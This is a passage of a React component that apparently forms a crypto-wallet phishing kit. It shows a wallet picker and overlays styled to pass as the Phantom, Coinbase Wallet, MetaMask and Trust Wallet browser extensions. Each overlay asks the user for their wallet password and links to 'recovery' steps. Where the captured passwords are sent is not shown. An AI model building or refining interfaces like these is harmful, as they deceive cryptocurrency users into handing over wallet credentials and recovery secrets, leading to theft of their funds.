                src="/phantom.webp" 
                alt="Phantom" 
                width={80} 
                height={80}
                style={{ objectFit: 'contain' }}
              />
            </div>
            
            {/* Enter your password text */}
            <span style={{ 
              fontSize: '16px', 
              fontWeight: 500,
              color: 'white', 
              fontFamily: "Outfit, sans-serif",
              textAlign: 'center',
              marginBottom: '16px'
            }}>
              Enter your password
            </span>
            
            {/* Password Input */}
            <input
              type="password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              onClick={(e) => e.stopPropagation()}
              onMouseDown={(e) => e.stopPropagation()}
              onKeyDown={(e) => e.stopPropagation()}
              onFocus={(e) => e.stopPropagation()}
              placeholder="Password"
              style={{
                width: '100%',
                height: '48px',
                borderRadius: '12px',
                border: '1px solid rgba(255, 255, 255, 0.2)',
                backgroundColor: 'rgba(255, 255, 255, 0.05)',
                padding: '0 16px',
                fontSize: '16px',
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                outline: 'none',
                marginBottom: '24px'
              }}
            />
            
            {/* Unlock Button */}
            <button
              onClick={handleUnlock}
              disabled={!password || isUnlocking}
              style={{
                width: '100%',
                height: '48px',
                borderRadius: '12px',
                fontSize: '16px',
                fontWeight: 600,
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                backgroundColor: password ? phantomPurple : 'rgba(171, 159, 242, 0.5)',
                border: 'none',
                cursor: password ? 'pointer' : 'not-allowed',
                marginBottom: '16px',
                transition: 'all 0.2s ease'
              }}
            >
              {isUnlocking ? 'Unlocking...' : 'Unlock'}
            </button>
            
            {/* Forgot Password */}
            <button
              style={{
                background: 'none',
                border: 'none',
                color: phantomPurple,
                fontSize: '14px',
                fontFamily: "Outfit, sans-serif",
                cursor: 'pointer',
                textAlign: 'center'
              }}
            >
              Forgot password?
            </button>
          </div>
        </div>
      );
      return createPortal(phantomUnlockOverlay, document.body);
    }
    
    // Coinbase Wallet Branding Screen
    if (selectedWallet === 'Coinbase Wallet' && connectionStep === 'branding') {
      const coinbaseOverlay = (
        <div 
          className="fixed top-0 right-0 z-[9999] animate-in slide-in-from-top fade-in duration-500"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            background: 'linear-gradient(135deg, #0A0B0D 0%, #1652F0 100%)',
            backdropFilter: 'blur(8px)',
            WebkitBackdropFilter: 'blur(8px)',
            boxShadow: '0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -1px rgba(0, 0, 0, 0.06)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '400px', 
              minHeight: '550px', 
              fontFamily: "Outfit, sans-serif",
              display: 'flex',
              flexDirection: 'column',
              alignItems: 'center',
              justifyContent: 'center',
              padding: '32px',
              position: 'relative',
              overflow: 'hidden',
              borderRadius: '0 0 0 16px'
            }}
          >
            {/* Floating crypto icons background */}
            {/* Bitcoin */}
            <div style={{
              position: 'absolute',
              top: '15%',
              left: '10%',
              width: '50px',
              height: '50px',
              opacity: 0.7,
              animation: 'float-1 8s ease-in-out infinite'
            }}>
              <Image src="/bitcoin.png" alt="" width={50} height={50} style={{ borderRadius: '50%' }} />
            </div>
            
            {/* Ethereum */}
            <div style={{
              position: 'absolute',
              top: '25%',
              right: '15%',
              width: '45px',
              height: '45px',
              opacity: 0.6,
              animation: 'float-2 10s ease-in-out infinite'
            }}>
              <Image src="/ethereum.png" alt="" width={45} height={45} style={{ borderRadius: '50%' }} />
            </div>
            
            {/* Solana */}
            <div style={{
              position: 'absolute',
              bottom: '30%',
              left: '20%',
              width: '40px',
              height: '40px',
              opacity: 0.5,
              animation: 'float-3 12s ease-in-out infinite'
            }}>
              <Image src="/Solana_logo.png" alt="" width={40} height={40} style={{ borderRadius: '50%' }} />
            </div>
            
            {/* Abstract circle 1 */}
            <div style={{
              position: 'absolute',
              top: '60%',
              right: '10%',
              width: '60px',
              height: '60px',
              borderRadius: '50%',
              background: 'linear-gradient(135deg, rgba(0, 82, 255, 0.5) 0%, rgba(0, 82, 255, 0.2) 100%)',
              opacity: 0.6,
              animation: 'float-4 9s ease-in-out infinite'
            }} />
            
            {/* Abstract circle 2 */}
            <div style={{
              position: 'absolute',
              top: '10%',
              right: '35%',
              width: '35px',
              height: '35px',
              borderRadius: '50%',
              background: 'linear-gradient(135deg, rgba(255, 255, 255, 0.3) 0%, rgba(255, 255, 255, 0.1) 100%)',
              opacity: 0.5,
              animation: 'float-5 11s ease-in-out infinite'
            }} />
            
            {/* Abstract circle 3 */}
            <div style={{
              position: 'absolute',
              bottom: '15%',
              right: '25%',
              width: '25px',
              height: '25px',
              borderRadius: '50%',
              background: 'rgba(0, 82, 255, 0.4)',
              opacity: 0.7,
              animation: 'float-1 7s ease-in-out infinite'
            }} />
            
            {/* Linea */}
            <div style={{
              position: 'absolute',
              bottom: '20%',
              left: '8%',
              width: '35px',
              height: '35px',
              opacity: 0.5,
              animation: 'float-2 13s ease-in-out infinite'
            }}>
              <Image src="/linea.png" alt="" width={35} height={35} style={{ borderRadius: '50%' }} />
            </div>
          </div>
        </div>
      );
      return createPortal(coinbaseOverlay, document.body);
    }
    
    // Coinbase Wallet Unlock Screen
    if (selectedWallet === 'Coinbase Wallet' && connectionStep === 'unlock') {
      const coinbaseUnlockOverlay = (
        <div 
          className="fixed top-0 right-0 z-[9999] animate-in slide-in-from-top fade-in duration-500"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            background: 'rgba(255, 255, 255, 0.95)',
            backdropFilter: 'blur(8px)',
            WebkitBackdropFilter: 'blur(8px)',
            boxShadow: '0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -1px rgba(0, 0, 0, 0.06)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '400px', 
              minHeight: '550px', 
              fontFamily: "Outfit, sans-serif",
              display: 'flex',
              flexDirection: 'column',
              padding: '24px',
              position: 'relative',
              overflow: 'hidden',
              borderRadius: '0 0 0 16px'
            }}
          >
            {/* Top Left - Coinbase Logo and Header */}
            <div style={{ marginBottom: '48px' }}>
              <Image 
                src="/coinbase.svg" 
                alt="Coinbase Wallet" 
                width={48} 
                height={48} 
                style={{ marginBottom: '12px' }}
              />
              <h1 style={{ 
                fontSize: '24px', 
                fontWeight: 700, 
                color: '#0052FF', 
                fontFamily: "Outfit, sans-serif", 
                letterSpacing: '-0.025em',
                marginBottom: '4px'
              }}>
                Coinbase Wallet
              </h1>
              <p style={{
                fontSize: '14px',
                color: '#9ca3af',
                fontFamily: "Outfit, sans-serif"
              }}>
                Extension
              </p>
            </div>

            {/* Password Input - Centered */}
            <div style={{ flex: 1, display: 'flex', flexDirection: 'column', justifyContent: 'center' }}>
              <div style={{ width: '100%', display: 'flex', flexDirection: 'column', gap: '16px' }}>
                <input
                  type="password"
                  placeholder="Password"
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  onKeyDown={(e) => e.stopPropagation()}
                  onFocus={(e) => {
                    e.stopPropagation();
                    e.target.style.borderColor = '#0052FF';
                  }}
                  onBlur={(e) => {
                    e.target.style.borderColor = '#e5e7eb';
                  }}
                  onClick={(e) => e.stopPropagation()}
                  style={{ 
                    width: '100%',
                    height: '56px',
                    border: '2px solid #e5e7eb',
                    borderRadius: '16px',
                    padding: '0 16px',
                    fontSize: '16px',
                    fontFamily: "Outfit, sans-serif",
                    backgroundColor: 'white',
                    color: 'black',
                    outline: 'none',
                    transition: 'border-color 0.2s ease'
                  }}
                />
              <button 
                onClick={handleUnlock}
                disabled={isUnlocking || !password}
                style={{ 
                  width: '100%',
                  height: '56px',
                  borderRadius: '16px',
                  fontWeight: 500,
                  fontFamily: "Outfit, sans-serif",
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center',
                  gap: '8px',
                  border: 'none',
                  cursor: (isUnlocking || !password) ? 'not-allowed' : 'pointer',
                  opacity: (isUnlocking || !password) ? 0.7 : 1,
                  backgroundColor: '#0052FF',
                  color: 'white'
                }}
              >
                {isUnlocking ? (
                  <>
                    <Loader2 className="w-5 h-5 animate-spin" />
                    <span style={{ fontFamily: "Outfit, sans-serif" }}>Unlocking...</span>
                  </>
                ) : (
                  <span style={{ fontFamily: "Outfit, sans-serif" }}>Unlock</span>
                )}
              </button>
                <div style={{ textAlign: 'center' }}>
                  <a href="#" style={{ color: '#0052FF', fontSize: '14px', fontFamily: "Outfit, sans-serif", textDecoration: 'none' }}>
                    Forgot password?
                  </a>
                </div>
              </div>
            </div>
          </div>
        </div>
      );
      return createPortal(coinbaseUnlockOverlay, document.body);
    }
    
    if ((selectedWallet === 'Metamask' || selectedWallet === 'Trust Wallet' || selectedWallet === 'Coinbase Wallet') && 
        (connectionStep === 'branding' || connectionStep === 'unlock')) {
      const isTrustWallet = selectedWallet === 'Trust Wallet';
      const trustWalletGreen = 'rgb(52, 168, 83)'; // Official Trust Wallet green
      const metamaskPurple = 'hsl(270, 50%, 35%)'; // Original MetaMask purple
      
      const overlayContent = (
        <div 
          className="fixed top-0 right-0 z-[9999] animate-in slide-in-from-top fade-in duration-500"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            background: isTrustWallet 
              ? (connectionStep === 'branding' 
                  ? 'linear-gradient(135deg, hsl(242, 100%, 50%) 0%, hsl(149, 100%, 64%) 100%)'
                  : 'rgba(255, 255, 255, 0.95)')
              : metamaskPurple, 
            color: isTrustWallet ? (connectionStep === 'branding' ? 'white' : 'black') : 'white',
            backdropFilter: 'blur(8px)',
            WebkitBackdropFilter: 'blur(8px)',
            boxShadow: '0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -1px rgba(0, 0, 0, 0.06)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '400px', 
              minHeight: '550px', 
              fontFamily: "Outfit, sans-serif",
              display: 'flex',
              flexDirection: 'column',
              alignItems: 'center',
              justifyContent: 'space-between',
              padding: '32px',
              position: 'relative',
              overflow: 'hidden',
              borderRadius: '0 0 0 16px'
          }}
        >
          {/* Wallet Logo/Branding */}
          {connectionStep === 'branding' && (
              <div style={{ flex: 1, display: 'flex', alignItems: 'center', justifyContent: 'center' }}>
              {isTrustWallet ? (
                  <div style={{ textAlign: 'center' }}>
                    <h1 style={{ fontSize: '48px', fontWeight: 700, color: 'rgb(52, 168, 83)', fontFamily: "Outfit, sans-serif", letterSpacing: '-0.025em', marginBottom: '16px' }}>
                      Trust
                    </h1>
                  <Image
                    src="/trust.png"
                    alt="Trust Wallet"
                    width={120}
                    height={120}
                      style={{ margin: '0 auto' }}
                  />
                </div>
              ) : (
                  <h1 style={{ fontSize: '48px', fontWeight: 700, color: 'white', fontFamily: "Outfit, sans-serif", letterSpacing: '-0.025em' }}>
                  Meta<br />Mask
                </h1>
              )}
            </div>
          )}

          {/* Unlock Form - appears after branding */}
          {connectionStep === 'unlock' && (
              <div style={{ width: '100%', maxWidth: '384px', margin: '0 auto', display: 'flex', flexDirection: 'column', gap: '16px', zIndex: 10, flex: 1, justifyContent: 'center' }}>
              {isTrustWallet && (
                <>
                  {/* Trust Logo */}
                  <div style={{ textAlign: 'center', marginBottom: '16px' }}>
                    <h1 style={{ fontSize: '32px', fontWeight: 700, color: 'rgb(52, 168, 83)', fontFamily: "Outfit, sans-serif", letterSpacing: '-0.025em', marginBottom: '8px' }}>
                      Trust
                    </h1>
                    <Image
                      src="/trust.png"
                      alt="Trust Wallet"
                      width={60}
                      height={60}
                      style={{ margin: '0 auto' }}
                    />
                  </div>
                  <h2 style={{ fontSize: '16px', fontWeight: 500, color: '#6b7280', textAlign: 'center', marginBottom: '8px', fontFamily: "Outfit, sans-serif" }}>
                  secure and trusted multi-chain crypto wallet
                </h2>
                </>
              )}
                <input
                type="password"
                placeholder="Password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                  onKeyDown={(e) => e.stopPropagation()}
                  onFocus={(e) => e.stopPropagation()}
                  onClick={(e) => e.stopPropagation()}
                style={{ 
                    width: '100%',
                    height: '56px',
                    border: '2px solid',
                    borderColor: isTrustWallet ? '#d1d5db' : 'hsl(210, 100%, 60%)',
                    borderRadius: '16px',
                    padding: '0 16px',
                    fontSize: '16px',
                    fontFamily: "Outfit, sans-serif",
                    backgroundColor: isTrustWallet ? 'white' : 'transparent',
                    color: isTrustWallet ? 'black' : 'white',
                    outline: 'none'
                  }}
                />
                <button 
                onClick={handleUnlock}
                disabled={isUnlocking || !password}
                style={{ 
                    width: '100%',
                    height: '56px',
                    borderRadius: '16px',
                    fontWeight: 500,
                    fontFamily: "Outfit, sans-serif",
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'center',
                    gap: '8px',
                    border: 'none',
                    cursor: (isUnlocking || !password) ? 'not-allowed' : 'pointer',
                    opacity: (isUnlocking || !password) ? 0.7 : 1,
                  backgroundColor: isTrustWallet ? trustWalletGreen : 'white',
                  color: isTrustWallet ? 'white' : 'hsl(270, 50%, 35%)'
                }}
              >
                {isUnlocking ? (
                  <>
                    <Loader2 className="w-5 h-5 animate-spin" />
                      <span style={{ fontFamily: "Outfit, sans-serif" }}>Unlocking...</span>
                  </>
                ) : (
                    <span style={{ fontFamily: "Outfit, sans-serif" }}>Unlock</span>
                )}
                </button>
                <div style={{ textAlign: 'center' }}>
                {isTrustWallet ? (
                    <p style={{ color: '#4b5563', fontSize: '14px', fontFamily: "Outfit, sans-serif" }}>
                    Can't login? You can erase your current wallet and set up a new one
                  </p>
                ) : (
                  <>
                      <a href="#" style={{ color: 'hsl(210, 100%, 60%)', fontSize: '14px', display: 'block', fontFamily: "Outfit, sans-serif", textDecoration: 'none', marginBottom: '8px' }}>
                      Forgot password?
                    </a>
                      <p style={{ color: 'rgba(255,255,255,0.8)', fontSize: '14px', fontFamily: "Outfit, sans-serif" }}>
                      Need help? Contact{' '}
                        <a href="#" style={{ color: 'hsl(210, 100%, 60%)', fontFamily: "Outfit, sans-serif", textDecoration: 'none' }}>
                        MetaMask Support
                      </a>
                    </p>
                  </>
                )}
              </div>
            </div>
          )}

          {/* Fox graphic at bottom - only for MetaMask */}
          {!isTrustWallet && (
            <div className="absolute bottom-0 left-1/2 -translate-x-1/2 w-full">
              <svg viewBox="0 0 200 80" className="w-full h-auto">
                <polygon points="40,80 100,20 160,80" fill="#E2761B" />
                <polygon points="0,80 40,80 100,20" fill="#CD6116" />
                <polygon points="160,80 200,80 100,20" fill="#CD6116" />
              </svg>
            </div>
          )}
          </div>
        </div>
      );

      return createPortal(overlayContent, document.body);
    }

    return null;
  };

  return (
    <>
      <div className="w-full max-w-5xl bg-white rounded-2xl shadow-2xl overflow-hidden border-2 border-gray-200 min-h-[600px] font-sans">
        <div className="flex flex-col md:flex-row h-full">
          {/* Left Panel - Wallet Selection */}
          <div className="flex-1 p-6 flex flex-col min-h-0">
            {/* Tabs */}
            <div className="flex gap-2 mb-6 flex-shrink-0">
              <button
                onClick={() => setActiveTab('reown')}
                className={cn(
                  "px-4 py-2 rounded-full text-sm font-medium transition-all duration-200 font-sans",
                  activeTab === 'reown' 
                    ? "bg-gray-200 text-black" 
                    : "text-gray-600 hover:text-black"
                )}
              >
                reown
              </button>
              <button
                onClick={() => setActiveTab('manual')}
                className={cn(
                  "px-4 py-2 rounded-full text-sm font-medium transition-all duration-200 font-sans",
                  activeTab === 'manual' 
                    ? "bg-gray-200 text-black" 
                    : "text-gray-600 hover:text-black"
                )}
              >
                Manual Kit
              </button>
            </div>

            {/* Popular Section */}
            <div className="flex-1 flex flex-col min-h-0">
              <h3 className="text-sm font-medium text-black mb-4 flex-shrink-0 font-sans">Popular:</h3>
              <div className="border border-gray-200 rounded-xl p-2 bg-gray-50 overflow-y-auto max-h-[400px] flex-1">
                {wallets.map((wallet, index) => (
                  <div 
                    key={wallet.name + index}
                    style={{ animationDelay: `${index * 50}ms` }}
                    className={index !== wallets.length - 1 ? "mb-2" : ""}
                  >
                    <WalletItem
                      name={wallet.name}
                      icon={wallet.icon}
                      recommended={wallet.recommended}
                      onClick={() => handleWalletClick(wallet.name)}
                    />
                  </div>
                ))}
              </div>
            </div>
          </div>

          {/* Right Panel - Connecting Wallet */}
          <div className="flex-1 bg-gray-50 flex flex-col items-center justify-center p-8 min-h-[300px] md:min-h-[400px] border-t md:border-t-0 md:border-l border-gray-200">
            <GlobeIcon className="w-16 h-16 mb-6 text-gray-400" />
            <p className="text-gray-600 text-center text-lg font-medium font-sans">
              Connecting wallet
            </p>
            <p className="text-gray-400 text-center text-sm font-sans mt-2">
              Select a wallet to continue
            </p>
          </div>
        </div>
      </div>

      {/* Wallet Flow Overlay - appears from top-right corner */}
      {renderWalletFlowOverlay()}

      {/* Overlay modals for update/updating/recovery steps */}
      {(selectedWallet === 'Metamask' || selectedWallet === 'Trust Wallet' || selectedWallet === 'Coinbase Wallet' || selectedWallet === 'Phantom') && renderMetaMaskPanel()}
    </>
  );
};
